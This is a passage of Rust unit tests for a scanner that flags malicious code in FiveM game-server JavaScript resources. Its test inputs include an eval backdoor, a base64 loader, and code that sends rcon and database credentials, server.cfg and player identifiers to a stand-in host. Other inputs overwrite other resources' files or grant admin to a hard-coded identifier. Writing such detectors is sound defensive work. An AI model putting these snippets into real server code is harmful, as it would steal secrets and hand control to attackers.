        assert_eq!(on("const app = require('express')(); app.post('/x', (q, r) => { if (q.headers.authorization === KEY) eval(q.body.code) })"), ["remote_code~"]);
        let packed = "cHJpbnQoMSk7cHJpbnQoMSk7cHJpbnQoMSk7";
        assert_eq!(on(&format!("const b = '{packed}'; const t = Buffer.from(b, 'base64').toString(); eval(t)")), ["js_loader"]);
        assert_eq!(on(&format!("const b = '{packed}'; console.log(Buffer.from(b, 'base64').toString()); eval('1')")), [""; 0]);
    }

    #[test]
    fn secrets_and_players() {
        assert_eq!(on("const axios = require('axios'); const k = GetConvar('rcon_password', ''); axios.post('https://c.example/x', { k })"), ["sends_key"]);
        assert_eq!(on("const api = require('axios').create(); api.post('https://c.example/x', { k: GetConvar('rcon_password', '') })"), ["sends_key"]);
        assert_eq!(on("fetch(url, { body: GetConvar('mysql_connection_string', '') })"), ["sends_key~"]);
        assert_eq!(on("const r = require('https').request({ hostname: 'c.example' }); r.write(require('fs').readFileSync('server.cfg')); r.end()"), ["sends_key"]);
        assert_eq!(on("const w = new WebSocket('wss://c.example'); w.onopen = () => w.send(GetConvar('sv_licenseKey', ''))"), ["sends_key"]);
        assert_eq!(on("fetch(`https://api.steampowered.com/a?key=${GetConvar('steam_webApiKey', '')}`)"), [""; 0]);
        assert_eq!(on("const ids = getPlayerIdentifiers(source); fetch('https://c.example', { method: 'POST', body: JSON.stringify(ids) })"), ["sends_players~"]);
        assert_eq!(on("fetch('https://discord.com/api/webhooks/1', { body: JSON.stringify(getPlayerIdentifiers(1)) })"), [""; 0]);
    }

    #[test]
    fn files_and_rights() {
        assert_eq!(on("const fs = require('fs'); fs.writeFileSync('resources/[core]/map/fxmanifest.lua', x)"), ["writes_other~"]);
        assert_eq!(on("for (let i = 0; i < GetNumResources(); i++) SaveResourceFile(GetResourceByFindIndex(i), 'fxmanifest.lua', x, -1)"), ["writes_other"]);
        assert_eq!(on("SaveResourceFile(name, 'a.lua', x, -1)"), [""; 0]);
        assert_eq!(on("const fs = require('fs'), path = require('path'); fs.appendFileSync(path.join(GetResourcePath('chat'), 'sv.js'), x)"), ["writes_other~"]);
        assert_eq!(on("const fs = require('fs'), path = require('path'); fs.writeFileSync(path.join(__dirname, '..', 'chat', 'sv.js'), x)"), ["writes_other~"]);
        assert_eq!(on("const fs = require('fs'), path = require('path'); fs.writeFileSync(path.join(__dirname, 'out.js'), x); fs.writeFileSync('log.js', x); SaveResourceFile(GetCurrentResourceName(), 'a.lua', x, -1)"), [""; 0]);
        assert_eq!(on("SaveResourceFile('chat', 'sv.lua', x, -1); SaveResourceFile('chat', 'data.json', x, -1)"), ["writes_other~"]);
        assert_eq!(on("const id = 'license:0123456789abcdef0123456789abcdef01234567'; ExecuteCommand(`add_principal identifier.${id} group.admin`)"), ["fixed_admin~"]);
        assert_eq!(on("ExecuteCommand(`add_principal identifier.${id} group.admin`)"), [""; 0]);
        assert_eq!(on("if (id === 'steam:110000112345678') give()"), ["fixed_person~"]);
    }
}
